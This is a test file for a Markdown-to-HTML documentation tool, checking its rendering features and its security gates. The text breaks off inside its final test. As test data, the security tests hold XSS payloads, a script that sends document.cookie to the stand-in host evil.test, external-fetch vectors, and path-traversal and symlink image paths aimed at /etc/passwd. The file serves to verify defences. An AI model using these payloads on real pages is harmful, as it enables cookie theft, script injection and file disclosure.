import assert from 'node:assert/strict';
import fs from 'node:fs';
import { test } from 'node:test';
import { checkPageHtml } from '../../packages/cli/cli/check.js';
import { loadKitCss } from '../../packages/cli/cli/css.js';
import { ENHANCE_JS, buildMarkdownFile, localImageReader } from '../../packages/cli/cli/page.ts';
import { compileMd, isJapanese, pageAroundFragment, unescapeHtml } from '../../packages/cli/studio/js/compiler.ts';
import { pageScriptSources } from './page-script.js';
import { REPO, dockit, temporaryDirectory } from './run.js';

const BUILT_CSS = `${REPO}/packages/cli/assets/kit.css`;
const SRC_SAMPLE = `${REPO}/apps/web/sample.md`;

const countOf = (text, needle) => text.split(needle).length - 1;
const readUtf8 = file => fs.readFileSync(file, 'utf-8');

function buildPage(name, md) {
  const dir = temporaryDirectory('dockit-compiler-');
  const src = `${dir}/${name}.md`;
  const out = `${dir}/${name}.html`;
  fs.writeFileSync(src, md);
  const r = dockit(['html', src, '-o', out]);
  assert.equal(r.code, 0, r.stderr);
  return readUtf8(out);
}

const wrapBody = (body, kit) => pageAroundFragment(body, { title: 'T', lang: 'en' }, { kitCss: kit, kitJs: ENHANCE_JS }).fullHtml;

const TAG_NAME = /<([a-zA-Z][^\t\n\r\f />\x00]*)(?:\s|\/(?!>))*/y;
const ATTRIBUTE = /([^\s/>][^\s/=>]*)(?:\s*=+\s*('[^']*'|"[^"]*"|(?!['"])[^>\s]*))?(?:\s|\/(?!>))*/y;
const RAW_TEXT_TAGS = new Set(['script', 'style']);

function attributeValue(raw) {
  if (raw === undefined) return null;
  const quoted = /^'[\s\S]*'$|^"[\s\S]*"$/.test(raw);
  return unescapeHtml(quoted ? raw.slice(1, -1) : raw);
}

function attributesFrom(html, at) {
  const attrs = [];
  ATTRIBUTE.lastIndex = at;
  let m = ATTRIBUTE.exec(html);
  while (m && m[0]) {
    attrs.push([m[1].toLowerCase(), attributeValue(m[2])]);
    m = ATTRIBUTE.exec(html);
  }
  return { attrs, at: m ? ATTRIBUTE.lastIndex : at };
}

function endAfter(html, marker, from) {
  const at = html.indexOf(marker, from);
  return at < 0 ? html.length : at + marker.length;
}

function startTagAt(html, lower, at) {
  TAG_NAME.lastIndex = at;
  const tag = TAG_NAME.exec(html)[1].toLowerCase();
  const { attrs, at: attrsEnd } = attributesFrom(html, TAG_NAME.lastIndex);
  const tagEnd = endAfter(html, '>', attrsEnd);
  if (!RAW_TEXT_TAGS.has(tag)) return { end: tagEnd, start: { tag, attrs }, raw: '' };
  const close = lower.indexOf(`</${tag}`, tagEnd);
  const rawEnd = close < 0 ? html.length : close;
  return { end: rawEnd, start: { tag, attrs }, raw: html.slice(tagEnd, rawEnd) };
}

function markupAt(html, lower, at) {
  if (html.startsWith('<!--', at)) return { end: endAfter(html, '-->', at + 4) };
  if (html.startsWith('</', at)) return { end: endAfter(html, '>', at) };
  if (/^<[a-zA-Z]/.test(html.slice(at, at + 2))) return startTagAt(html, lower, at);
  if (html.startsWith('<!', at) || html.startsWith('<?', at)) return { end: endAfter(html, '>', at) };
  return { end: at + 1 };
}

const isDataIsland = ({ tag, attrs }) => tag === 'script' && attrs.some(([k, v]) => k === 'id' && v === 'dk-data');

function recordStartTag(found, { start, raw }) {
  found.tags.push(start.tag);
  found.events.push(...start.attrs.filter(([k]) => k.startsWith('on')).map(([k]) => [start.tag, k]));
  if (isDataIsland(start)) found.island += raw;
}

function collectTagsEventsAndIsland(html) {
  const lower = html.toLowerCase();
  const found = { events: [], tags: [], island: '' };
  let at = html.indexOf('<');
  while (at >= 0) {
    const markup = markupAt(html, lower, at);
    if (markup.start) recordStartTag(found, markup);
    at = html.indexOf('<', markup.end);
  }
  return found;
}

function rowsWithMoreCellsThanTheHeader(name, body) {
  const split = [];
  for (const table of body.match(/<table\b[\s\S]*?<\/table>/g) ?? []) {
    const parts = table.split('</thead>');
    const header = (parts[0].match(/<th\b/g) ?? []).length;
    const rows = parts.at(-1).match(/<tr>[\s\S]*?<\/tr>/g) ?? [];
    split.push(...rows.filter(row => (row.match(/<t[hd]\b/g) ?? []).length > header).map(row => `${name}: ${[...row].slice(0, 120).join('')}`));
  }
  return split;
}

const markdownIn = dir => fs.readdirSync(`${REPO}/${dir}`).filter(name => name.endsWith('.md')).map(name => `${REPO}/${dir}/${name}`);

test('sample passes check cli', () => {
  const dir = temporaryDirectory('dockit-compiler-');
  const outHtml = `${dir}/sample.html`;
  const build = dockit(['html', SRC_SAMPLE, '-o', outHtml]);
  assert.equal(build.code, 0, build.stderr);
  const check = dockit(['check', outHtml]);
  assert.equal(check.code, 0, check.stderr);
});

test('language detection ignores html code markdown fences and inline code issue 59', () => {
  assert.equal(isJapanese('<p>English prose</p><pre><code>日本語コード</code></pre>'), false);
  assert.equal(isJapanese('<p>Settings を開いて Model を選びます。</p>'), true);
  assert.equal(isJapanese('English prose.\n\n```text\n日本語のコードブロックです日本語のコードブロックです\n```\n'), false);
  assert.equal(isJapanese('Run `日本語のコマンド名です日本語のコマンド名です` now.'), false);
  assert.equal(isJapanese('設定を開きます。\n\n```sh\nexport MODEL=default\n```\n'), true);
});

test('directives and views', () => {
  const md = `---
badge: manual
lead: Fast test manual.
---

# Tool Manual

:::home
:::cards 2
### [Adjust Speed](#speed)

Change timing quickly.
:::
:::

:::view speed
## Adjust Speed

:::how
[Settings]{.badge} Set \`speed\` to \`fast\`
:::

:::ba Slow | Fast
Old way

---

New way with [[⌘]] [[K]] and [tip]{tip="Helpful explanation"}
:::
:::
`;
  const built = buildPage('manual', md);
  assert.ok(built.includes('<html lang="en">'));
  assert.ok(built.includes('class="dk-tabs"'));
  assert.ok(built.includes('href="#speed"'));
  assert.ok(built.includes('class="dk-btn dk-btn-ghost"'));
  assert.ok(built.includes('<kbd class="dk-kbd">⌘</kbd>'));
  assert.ok(built.includes('class="dk-help"'));
  assert.ok(built.includes('Helpful explanation'));
});

test('universal readability glossary ruby mark dash tldr steps', () => {
  const md = `# Universal Doc

:::tldr 3行まとめ
- ==結論==を先に示します。
:::

## Section 1

{錯視|さくし} と WCAG AA について --- 4--8px の範囲で説明します。2回目の WCAG AA はうるさくしない。

## Section 2

別セクションで WCAG AA が出たら再度 \`?\` バルーンが付きます。

:::steps
1. First step
2. Second step
:::

:::glossary
- WCAG AA: 4.5:1 以上のコントラスト基準。
:::
`;
  const built = buildPage('u', md);
  assert.ok(built.includes('<section class="dk-tldr"'));
  assert.ok(built.includes('<mark class="dk-mark">結論</mark>'));
  assert.ok(built.includes('<ruby>錯視<rp>(</rp><rt>さくし</rt><rp>)</rp></ruby>'));
  assert.ok(built.includes('<span class="dk-dash" aria-hidden="true">—</span>'));
  assert.ok(built.includes('4–8px'));
  assert.ok(built.includes('<ol class="dk-steps">'));
  assert.ok(built.includes('<dl class="dk-glossary">'));
  assert.ok(built.includes('class="dk-progress"'));
  assert.ok(built.includes('data-set-scale="xl"'));
  assert.ok(built.includes('data-toggle-theme'));
  assert.ok(built.includes('data-speak-page'));
  assert.ok(built.includes('data-speak-section'));
  assert.ok(!built.includes('data-set-depth="simple"'), 'without :::deep blocks there is no depth toggle');
  const firstGlossaryUseInEachOfTwoSections = 2;
  assert.equal(countOf(built, 'class="dk-help"'), firstGlossaryUseInEachOfTwoSections);
});

test('analogy deep toggle and depth frontmatter', () => {
  const md = `---
depth: simple
---

# Layered Guide

## Overview

:::analogy Everyday example
Like organizing a desk.
:::

:::simple Plain summary
Short explanation for beginners.
:::

:::deep Under the hood
Complex binary format internals.
:::
`;
  const built = buildPage('d', md);
  assert.ok(built.includes('<html lang="en" data-depth="simple">'));
  assert.ok(built.includes('class="dk-analogy"'));
  assert.ok(built.includes('class="dk-simple"'));
  assert.ok(built.includes('class="dk-deep"'));
  assert.ok(built.includes('data-set-depth="simple"'));
  assert.ok(built.includes('data-deep-peek'));
  assert.ok(built.includes('data-mins-simple='));
});

test('prose table assigns fill column and allows wrapping', () => {
  const md = `# Table Test

| 設定（画面の表示） | 使う Role | 中身 | 既定 |
| --- | --- | --- | --- |
| Input | input | 入力クリップの種類を判定し、コード・ベース・メロディを自動で切り替える非常に詳しい説明文が入ります。 | auto |
| Mode | input | 弾いた和音を積み直すかそのままの高さで使うかを選ぶ詳しい説明文が入ります。 | revoice |
| Cands の右の ms（Live のパラメータ名は Window） | input | 少しズレて弾いた音を同じ和音としてまとめる許容幅の詳しい説明文です。 | 40 |
`;
  const built = buildPage('t', md);
  assert.ok(built.includes('class="dk-table-prose"'));
  assert.ok(built.includes('<col class="dk-col-fill">'));
  const css = readUtf8(BUILT_CSS);
  assert.ok(!css.includes('tbody th{font-weight:600;color:var(--ink-primary);white-space:nowrap'), 'row headers wrap instead of crushing prose cells');
});

const COMMAND_COLUMN_TABLE = `| Task | When to run it | Command |
| --- | --- | --- |
| Everything CI checks | Before every push; the pre-push hook runs it for you | \`make ci\` |
| The Node tests | After a compiler change, to compare the output with the goldens | \`make test-node\` |
| Rewrite the goldens | Only when a compiler change explains every difference in the output | \`DOCKIT_UPDATE_GOLDEN=1 make test-node\` |
| Drift | After editing src/kit.css | \`make check-drift\` |
`;

test('a column of inline code gets the width of its longest unbreakable token issue 142', () => {
  const body = compileMd(COMMAND_COLUMN_TABLE, 'commands.md').bodyHtml;
  assert.ok(
    body.startsWith('<div class="dk-table-wrap"><table class="dk-table-prose dk-table-code"><colgroup><col class="dk-col-sm"><col class="dk-col-fill"><col class="dk-col-lg"></colgroup>'),
    `DOCKIT_UPDATE_GOLDEN= needs the large column, where the prose share alone gave it the small one: ${body.slice(0, 220)}`,
  );
  assert.ok(body.includes('<code>DOCKIT_UPDATE_GOLDEN=<wbr>1 make test-<wbr>node</code>'), body);
  assert.ok(body.includes('<code>make check-<wbr>drift</code>'), body);
});

test('a code column is never narrowed below its longest token to fit the fill issue 142', () => {
  const md = '| Name | Meaning | Default | Example |\n| --- | --- | --- | --- |\n| out | Where the page is written, next to the source unless a folder is given here | the folder of the Markdown source file | `dockit html guide.md --out=build/reviewer_guide.html` |\n';
  const body = compileMd(md, 'narrow.md').bodyHtml;
  assert.ok(body.startsWith('<div class="dk-table-wrap"><table class="dk-table-prose dk-table-code"><colgroup><col class="dk-col-xs"><col class="dk-col-fill"><col class="dk-col-sm"><col class="dk-col-lg"></colgroup>'), body.slice(0, 220));
});

test('code in a wide script breaks between its characters and claims no wide column issue 142', () => {
  const md = '| 記法 | 説明 |\n| --- | --- |\n| `{漢字\\|ふりがな}` | 漢字の上にふりがなを振り、読みにくい語を読み手に助けるための記法です |\n';
  const body = compileMd(md, 'ruby.md').bodyHtml;
  assert.ok(body.startsWith('<div class="dk-table-wrap"><table class="dk-table-prose dk-table-code"><colgroup><col class="dk-col-sm"><col class="dk-col-fill"></colgroup>'), body.slice(0, 220));
});

test('inline code in a table breaks only after slashes hyphens and equals signs inside a token issue 142', () => {
  const md = '| Flag | Example |\n| --- | --- |\n| `--out=dist/site` | `/usr/bin/env -i a-b x==y` |\n\nOutside: `make check-drift`\n';
  const body = compileMd(md, 'flags.md').bodyHtml;
  assert.ok(body.includes('<td><code>/usr/<wbr>bin/<wbr>env -i a-<wbr>b x==<wbr>y</code></td>'), body);
  assert.ok(body.includes('<th><code>--out=<wbr>dist/<wbr>site</code></th>'), body);
  assert.ok(body.includes('<p>Outside: <code>make check-drift</code></p>'), 'inline code outside tables is untouched');
});

test('new command en and ja build cleanly', () => {
  const dir = temporaryDirectory('dockit-compiler-');
  const enMd = `${dir}/en.md`;
  const jaMd = `${dir}/ja.md`;
  for (const [file, lang] of [[enMd, 'en_US.UTF-8'], [jaMd, 'ja_JP.UTF-8']]) {
    const r = dockit(['new', file], { cwd: process.cwd(), env: { LC_ALL: undefined, LC_MESSAGES: undefined, LANG: lang } });
    assert.equal(r.code, 0, r.stderr);
  }
  assert.equal(dockit(['html', enMd, '-o', `${dir}/en.html`]).code, 0);
  assert.equal(dockit(['html', jaMd, '-o', `${dir}/ja.html`]).code, 0);
  assert.ok(readUtf8(`${dir}/en.html`).includes('<html lang="en">'));
  assert.ok(readUtf8(`${dir}/ja.html`).includes('<html lang="ja">'));
});

test('v23 search aliases picker filters and shared balloon', () => {
  const md = `# Interactive Manual

## First Section

Using 光学揃え and Optical Alignment here.

:::picker Choose Goal
### Beginner
Start with simple mode.

### Advanced
Open deep blocks.
:::

## Second Section

:::cards 2 filter
### Card A [Basic]
First card.

### Card B [Pro]
Second card.
:::

:::glossary
- Optical Alignment | 光学揃え: Balance for the human eye.
:::
`;
  const built = buildPage('v23', md);
  assert.ok(built.includes('id="dk-search"'));
  assert.ok(built.includes('id="dk-balloon"'));
  assert.ok(built.includes('id="dk-drawer"'));
  assert.ok(built.includes('data-open-glossary'));
  assert.ok(built.includes('id="dk-data"'));
  assert.ok(built.includes('id="glossary-optical-alignment"'));
  assert.ok(built.includes('class="dk-sec-num"'));
  assert.ok(built.includes('data-picker'));
  assert.ok(built.includes('data-filter="Basic"'));
  assert.ok(built.includes('data-filter="Pro"'));
  assert.equal(countOf(built, 'data-term="glossary-optical-alignment"'), 1, 'alias and canonical term share one glossary id, linked once');
});

test('book mode rewrites links and adds nav', () => {
  const p = temporaryDirectory('dockit-compiler-');
  fs.writeFileSync(`${p}/README.md`, '# Book\n\nSee [Chapter 1](01-start.md).\n');
  fs.writeFileSync(`${p}/01-start.md`, '# Chapter 1\n\nHello world.\n');
  const dist = `${p}/dist`;
  const r = dockit(['html', `${p}/README.md`, `${p}/01-start.md`, '-o', dist]);
  assert.equal(r.code, 0, r.stderr);
  const idx = readUtf8(`${dist}/index.html`);
  const ch1 = readUtf8(`${dist}/01-start.html`);
  assert.ok(idx.includes('href="01-start.html"'));
  assert.ok(ch1.includes('class="dk-book dk-book-top"'));
  assert.ok(ch1.includes('class="dk-book dk-book-bottom"'));
  assert.ok(ch1.includes('← Book'));
});

test('single build into another directory links sibling markdown as html', () => {
  const p = temporaryDirectory('dockit-compiler-');
  fs.writeFileSync(`${p}/a.md`, '# A\n\n[B](b.md) [C](c.md#part) [Gone](z.md) [Home](README.md) [Up](../b.md)\n');
  for (const name of ['b.md', 'c.md', 'README.md']) fs.writeFileSync(`${p}/${name}`, `# ${name}\n`);
  const r = dockit(['html', `${p}/a.md`, '-o', `${p}/site/a.html`]);
  assert.equal(r.code, 0, r.stderr);
  const built = readUtf8(`${p}/site/a.html`);
  for (const href of ['b.html', 'c.html#part', 'z.md', 'index.html', '../b.md']) {
    assert.ok(built.includes(`href="${href}"`), 'a sibling .md becomes its page; anything else is left alone');
  }
  const next = dockit(['html', `${p}/a.md`, '-o', `${p}/a.html`]);
  assert.equal(next.code, 0, next.stderr);
  assert.ok(readUtf8(`${p}/a.html`).includes('href="b.md"'), 'next to its source, a .md link still opens the .md');
});

test('no table row in the repository docs splits into more cells than its header', () => {
  const docs = [...markdownIn('docs'), ...markdownIn('apps/web/showcase'), SRC_SAMPLE, `${REPO}/README.md`, `${REPO}/README.ja.md`];
  const split = [];
  for (const doc of docs) {
    const name = doc.split('/').pop();
    const body = compileMd(readUtf8(doc), name, { readLocalImage: localImageReader(doc.slice(0, doc.lastIndexOf('/'))) }).bodyHtml;
    split.push(...rowsWithMoreCellsThanTheHeader(name, body));
  }
  assert.ok(docs.length > 5, docs.join(', '));
  assert.deepEqual(split, [], 'a | inside a cell, even in backticks, splits the row: write it as \\|');
});

test('asset inlining svg and png', () => {
  const p = temporaryDirectory('dockit-compiler-');
  fs.writeFileSync(`${p}/diag.svg`, '<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>');
  const minimalPngHeader = Buffer.from('\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR', 'latin1');
  fs.writeFileSync(`${p}/dot.png`, minimalPngHeader);
  fs.writeFileSync(`${p}/doc.md`, '# Assets\n\n![Diagram](diag.svg)\n\n![Dot](dot.png)\n');
  const r = dockit(['html', `${p}/doc.md`, '-o', `${p}/doc.html`]);
  assert.equal(r.code, 0, r.stderr);
  const built = readUtf8(`${p}/doc.html`);
  assert.ok(built.includes('<svg viewBox='));
  assert.ok(built.includes('data:image/png;base64,'));
});

test('images embed the same on runtimes without Uint8Array toBase64, such as Node 24 and older WebViews', () => {
  const p = temporaryDirectory('dockit-compiler-');
  const bytes = Buffer.from('\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR' + '\xff'.repeat(70000), 'latin1');
  fs.writeFileSync(`${p}/dot.png`, bytes);
  const native = Uint8Array.prototype.toBase64;
  delete Uint8Array.prototype.toBase64;
  try {
    const body = compileMd('# Assets\n\n![Dot](dot.png)\n', 'doc.md', { readLocalImage: localImageReader(p) }).bodyHtml;
    assert.ok(body.includes(`data:image/png;base64,${bytes.toString('base64')}"`));
  } finally {
    Object.defineProperty(Uint8Array.prototype, 'toBase64', { value: native, writable: true, configurable: true });
  }
});

function gateCases(kit) {
  const wrap = body => wrapBody(body, kit);
  return [
    ['inline_style', wrap('<p style="color:red">bad</p>'), kit, 'inline style= forbidden', '<p style=>'],
    ['external_img', wrap('<img src="https://evil.test/x.png" alt="x">'), kit, 'external fetch forbidden', '<img src>'],
    ['iframe_tag', wrap('<iframe srcdoc="x"></iframe>'), kit, 'external fetch forbidden', '<iframe>'],
    ['broken_anchor', wrap('<a href="#nonexistent">broken</a>'), kit, 'broken internal link #nonexistent', ''],
    [
      'card_view_mismatch',
      wrap('<a class="dk-card" href="#v"><h3 class="dk-card-title">Card A</h3></a><section class="dk-view" id="v"><h2>View B</h2></section>'),
      kit,
      "card heading 'Card A' != view #v heading 'View B'",
      '',
    ],
    ['missing_kit', '<!doctype html><html><body><h1>No Kit</h1></body></html>', kit, 'missing <style data-doc-kit>', ''],
    ['outdated_kit', wrap('<p>ok</p>'), kit + '/*newer*/', 'kit.css is outdated', ''],
    ['style_import', wrap('<style>@import "https://evil.test/a.css";</style>'), kit, 'external @import in <style>', ''],
    ['style_url', wrap('<style>body{background:url(https://evil.test/bg.png)}</style>'), kit, 'external url(https://evil.test/bg.png) in <style>', ''],
    ['event_handler', wrap('<p onclick="alert(1)">x</p>'), kit, 'script-capable markup forbidden', '<p onclick=>'],
    ['svg_onload', wrap('<svg onload=alert(1)></svg>'), kit, 'script-capable markup forbidden', '<svg onload=>'],
    ['script_url', wrap('<a href=" jav&#x61;script:alert(1)">x</a>'), kit, 'script-capable markup forbidden', '<a href=javascript:>'],
    ['form_action', wrap('<form action="javascript:x"></form>'), kit, 'script-capable markup forbidden', '<form action='],
    ['svg_image', wrap('<svg><image href="https://evil.test/x.png"/></svg>'), kit, 'external fetch forbidden', '<image href>'],
    ['svg_use', wrap('<svg><use xlink:href="https://evil.test/s.svg#a"/></svg>'), kit, 'external fetch forbidden', '<use xlink:href>'],
    ['ping', wrap('<a href="#x" id="x" ping="https://evil.test/p">x</a>'), kit, 'external fetch forbidden', '<a ping>'],
    ['form_post', wrap('<form action="https://evil.test/f"></form>'), kit, 'external fetch forbidden', '<form action>'],
    ['fig_style_url', wrap('<figure class="dk-fig"><div style="background:url(https://evil.test/b.png)"></div></figure>'), kit, 'external fetch forbidden', '<div style=url()>'],
    ['script_fetch', wrap("<script>fetch('https://evil.test/'+document.cookie)</script>"), kit, 'network call in <script>', ''],
  ];
}

function assertOneGateProblem([label, htmlDoc, expKit, mustHave, detail]) {
  const probs = checkPageHtml(htmlDoc, expKit);
  assert.equal(probs.length, 1, `${label}: expected exactly 1 problem, got ${JSON.stringify(probs)}`);
  assert.ok(probs[0].includes(mustHave), `${label}: unexpected message ${JSON.stringify(probs[0])}`);
  if (detail) assert.ok(probs[0].includes(detail), `${label}: missing detail ${JSON.stringify(detail)} in ${JSON.stringify(probs[0])}`);
}

test('security and consistency gates refuse bad pages', () => {
  const kit = loadKitCss();
  const cases = gateCases(kit);
  assert.equal(cases.length, 19);
  for (const gateCase of cases) assertOneGateProblem(gateCase);
  const figureWithItsOwnInlineStyle = wrapBody('<figure class="dk-fig"><svg><rect style="fill:red"/></svg></figure>', kit);
  assert.deepEqual(checkPageHtml(figureWithItsOwnInlineStyle, kit), []);
});

test('generated html has no markup injection paths', () => {
  const md =
    '# Paths\n\n' +
    '![<img src=x onerror=alert(1)>](data:image/png;base64,iVBORw0KGgo=)\n\n' +
    '<div onclick="alert(1)">Click</div>\n\n' +
    '<section>\n<script>alert(1)</script>\n</section>\n\n' +
    '<div class="ok">Safe <b>raw</b> HTML stays markup.</div>\n\n' +
    'Inline <span onmouseover="alert(1)">hover</span>, <svg/onload=alert(1)></svg> and <kbd>K</kbd>.\n\n' +
    '![logo](logo.svg)\n\n' +
    '![clean](clean.svg)\n\n' +
    ':::glossary\n' +
    '- Payload: <!-- <script> breaks pages that stop at the first `<`\n' +
    ':::\n\n' +
    '[Tip]{tip="<!--<script>"} and Payload.\n';
  const root = temporaryDirectory('dockit-compiler-');
  fs.writeFileSync(`${root}/logo.svg`, '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>');
  fs.writeFileSync(`${root}/clean.svg`, '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><rect width="1" height="1"/></svg>');
  const src = `${root}/paths.md`;
  fs.writeFileSync(src, md);
  const kit = loadKitCss();
  const out = buildMarkdownFile(src, { kitCss: kit });
  const c = collectTagsEventsAndIsland(out);
  assert.deepEqual(c.events, [], 'no event-handler attribute reaches the page');
  assert.equal(c.tags.filter(tag => tag === 'script').length, 2, 'only the data island and the page script are scripts');
  assert.ok(out.includes('<figcaption>&lt;img src=x onerror=alert(1)&gt;</figcaption>'), '(a) alt is escaped in the caption');
  assert.ok(out.includes('&lt;div onclick='), '(c) unsafe raw HTML is shown as text');
  assert.ok(out.includes('<div class="ok">Safe <b>raw</b> HTML stays markup.</div>'), 'safe raw HTML still passes');
  assert.ok(out.includes('<kbd>K</kbd>'));
  assert.ok(out.includes('&lt;span onmouseover='), '(c) unsafe inline HTML is shown as text');
  assert.ok(out.includes('<img src="data:image/svg+xml;base64,'), 'an SVG that can run script is embedded as an image');
  assert.ok(out.includes('<figure class="dk-fig" role="img" aria-label="clean"><svg'), 'a clean SVG is still inlined');
  assert.ok(!c.island.includes('<'), "(d) the JSON data island holds no '<' at all");
  const payload = JSON.parse(c.island);
  assert.ok(payload.glossary[0].desc.includes('<!-- <script>'));
  assert.deepEqual(checkPageHtml(out, kit), [], 'the built page passes dockit check');
});

const jsonUnicodeEscaped = text => [...text].map(c => ('"<>o'.includes(c) ? '\\' + 'u' + c.charCodeAt(0).toString(16).padStart(4, '0') : c)).join('');

test('raw html cannot take an id the reader script looks up, so it cannot stand in for the data island', () => {
  const payload = jsonUnicodeEscaped('"><img src=x onerror=alert(1)>');
  const md =
    '# Ids\n\n' +
    `<div id="dk-data" hidden>{"glossary":[{"id":"${payload}","term":"x","desc":"y"}],"search":[{"q":"a","href":"${payload}"}]}</div>\n\n` +
    '<div id="all">a</div>\n\n' +
    '<section id=dk-drawer-list>b</section>\n\n' +
    '<div id="&#100;k-search">c</div>\n\n' +
    'Inline <span id=\'dk-balloon\'>d</span>.\n\n' +
    '<div id="mine" class="dk-data">kept</div>\n';
  const out = compileMd(md, 'ids.md', { kitJs: ENHANCE_JS }).fullHtml;
  assert.equal(countOf(out, 'id="dk-data"'), 1, "only the page's own data island has the id");
  for (const shownAsText of ['&lt;div id="dk-data"', '&lt;div id="all"', '&lt;section id=dk-drawer-list', '&lt;div id="&amp;#100;k-search"', '&lt;span id=\'dk-balloon\'']) {
    assert.ok(out.includes(shownAsText), shownAsText);
  }
  assert.ok(out.includes('<div id="mine" class="dk-data">kept</div>'), 'other ids and classes still pass');
});

test('a view named after an id the reader script looks up gets a suffix, as a heading does', () => {
  const md = '# Views\n\n:::glossary\n- PR: pull request\n:::\n\nSee PR.\n\n:::view dk-data\nx\n:::\n\n:::view All\ny\n:::\n\n:::view mine\nz\n:::\n';
  const out = compileMd(md, 'views.md', { kitJs: ENHANCE_JS }).fullHtml;
  assert.equal(countOf(out, 'id="dk-data"'), 1, "only the page's own data island has the id");
  assert.equal(countOf(out, 'id="all"'), 1, "the all-on-one-page target stays the reader's");
  for (const id of ['dk-data-2', 'all-2', 'mine']) assert.ok(out.includes(`<section class="dk-view" id="${id}">`), id);
  assert.ok(out.includes('<a class="dk-tab" href="#dk-data-2">'), 'the tab follows the view');
});

test('the reader script puts page data into the page as text, never as markup', () => {
  const markupBuiltFromData = [...pageScriptSources().matchAll(/innerHTML=([^;]*)/g)].map(m => m[1]).filter(value => /\$\{(?!READER_TEXT\.)/.test(value));
  assert.deepEqual(markupBuiltFromData, []);
  assert.equal([...ENHANCE_JS.matchAll(/innerHTML=/g)].length, [...pageScriptSources().matchAll(/innerHTML=/g)].length, 'the shipped script sets markup where its source does, and nowhere else');
});

function writeImageTree(root, png) {
  const doc = `${root}/doc`;
  fs.mkdirSync(`${doc}/img`, { recursive: true });
  fs.writeFileSync(`${doc}/img/ok.png`, png);
  fs.writeFileSync(`${doc}/img/logo.svg`, '<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"></svg>');
  fs.writeFileSync(`${root}/secret.png`, Buffer.concat([png, Buffer.from('OUTSIDE-SECRET')]));
  fs.writeFileSync(`${doc}/fake.png`, 'password=OUTSIDE-SECRET');
  fs.writeFileSync(`${doc}/notes.txt`, 'OUTSIDE-SECRET');
  fs.writeFileSync(`${doc}/big.png`, Buffer.concat([png, Buffer.alloc(6 * 1024 * 1024)]));
  fs.symlinkSync(`${root}/secret.png`, `${doc}/link.png`);
  fs.writeFileSync(
    `${doc}/page.md`,
    '# Images\n\n' +
      '![ok](img/ok.png)\n\n' +
      '![logo](img/logo.svg)\n\n' +
      `![abs](${root}/secret.png)\n\n` +
      '![up](../secret.png)\n\n' +
      '![sneaky](img/../../secret.png)\n\n' +
      '![link](link.png)\n\n' +
      '![fake](fake.png)\n\n' +
      '![notes](notes.txt)\n\n' +
      '![big](big.png)\n\n' +
      'Inline ![iabs](/etc/passwd) and ![ilink](link.png).\n',
  );
  return doc;
}

test('local images are confined to the source tree', () => {
  const png = Buffer.concat([Buffer.from('\x89PNG\r\n\x1a\n', 'latin1'), Buffer.from('\x00\x00\x00\rIHDR', 'latin1'), Buffer.alloc(17)]);
  const root = temporaryDirectory('dockit-compiler-');
  const doc = writeImageTree(root, png);
  const r = dockit(['html', `${doc}/page.md`, '-o', `${root}/out.html`]);
  const out = r.code === 0 ? readUtf8(`${root}/out.html`) : '';
  assert.equal(r.code, 0, r.stderr + r.stdout);
  assert.ok(out.includes(`<img src="data:image/png;base64,${png.toString('base64')}" alt="ok">`));
  assert.ok(out.includes('<figure class="dk-fig" role="img" aria-label="logo"><svg'), 'an SVG in the tree is still inlined');
  assert.ok(!out.includes(Buffer.from('OUTSIDE-SECRET').toString('base64').slice(0, 12)), 'no outside bytes are embedded');
  assert.ok(!out.includes('OUTSIDE-SECRET'), 'no outside text is embedded');
  assert.equal(countOf(out, 'data:image/'), 1, 'only the one real image in the tree is embedded');
  for (const alt of ['abs', 'up', 'sneaky', 'link', 'fake', 'notes', 'big']) assert.ok(out.includes(`<p>${alt}</p>`), `a refused block image keeps its alt text: ${alt}`);
  assert.ok(out.includes('Inline iabs and ilink.'));
  assert.ok(!out.includes('secret.png'), 'a refused path is not echoed into the page');
  assert.ok(!out.includes('/etc/passwd'), 'a refused path is not echoed into the page');
  for (const altPath of ['secret.png', 'link.png', 'fake.png', 'notes.txt', 'big.png', '/etc/passwd']) assert.ok(r.stderr.includes(altPath), `a refused image is named on stderr: ${altPath}`);
  assert.ok(r.stderr.includes('warning'));
});

test('text is escaped exactly once on every path and entity references pass through issue 61', () => {
  const md = '# Q&A <Guide> &amp; more\n\n' + '## R&D plans\n\nAT&amp;T &copy; and a bare & here.\n\n' + '## Two\n\n[R&D]{tip="A & B <c>"} [q](https://example.com/s?a=1&b=2)\n';
  const src = `${temporaryDirectory('dockit-compiler-')}/esc.md`;
  fs.writeFileSync(src, md);
  const out = buildMarkdownFile(src, { kitCss: loadKitCss() });
  assert.ok(!out.includes('&amp;amp;'));
  assert.ok(!out.includes('&amp;lt;'));
  assert.ok(!out.includes('&amp;copy;'));
  assert.ok(out.includes('<title>Q&amp;A &lt;Guide&gt; &amp; more</title>'));
  assert.ok(out.includes('<a href="#r-d-plans">R&amp;D plans</a>'), 'the TOC entry');
  assert.ok(out.includes('aria-label="Link to R&amp;D plans"'));
  assert.ok(out.includes('<p>AT&amp;T &copy; and a bare &amp; here.</p>'));
  assert.ok(out.includes('href="https://example.com/s?a=1&amp;b=2"'));
  const data = JSON.parse(/<script id="dk-data" type="application\/json">(.*?)<\/script>/.exec(out)[1]);
  assert.equal(data.search[0].title, 'R&D plans');
  assert.equal(data.search[0].sub, 'AT&T © and a bare & here.');
  assert.deepEqual(data.terms['tip-1'], { title: 'R&D', desc: 'A & B <c>', href: '' });
});

test('directive inside a code fence is code and unknown unclosed or stray directives warn issue 66', () => {
  const md = ':::note Close\n```md\n:::\n```\nafter the fence\n:::\n\n' + ':::warnning Typo\nbody\n:::\n\n' + 'para\n:::\npara\n\n' + ':::deep Never closed\n## Hidden\n';
  const page = compileMd(md, '', { readLocalImage: localImageReader(REPO) });
  assert.ok(page.bodyHtml.includes('<pre><code>:::</code></pre></div>\n<p>after the fence</p></div>'));
  assert.deepEqual(page.warnings, [
    { line: 8, message: 'unknown directive :::warnning: its title is dropped and its body is shown as plain blocks' },
    { line: 13, message: "a ':::' line closes no directive: it is shown as text" },
    { line: 16, message: ':::deep is never closed: it runs to the end of the document' },
  ]);
});

test('headings lift the first h1 avoid page ids and speak the page language issue 67', () => {
  const kit = loadKitCss();
  const src = `${temporaryDirectory('dockit-compiler-')}/h.md`;
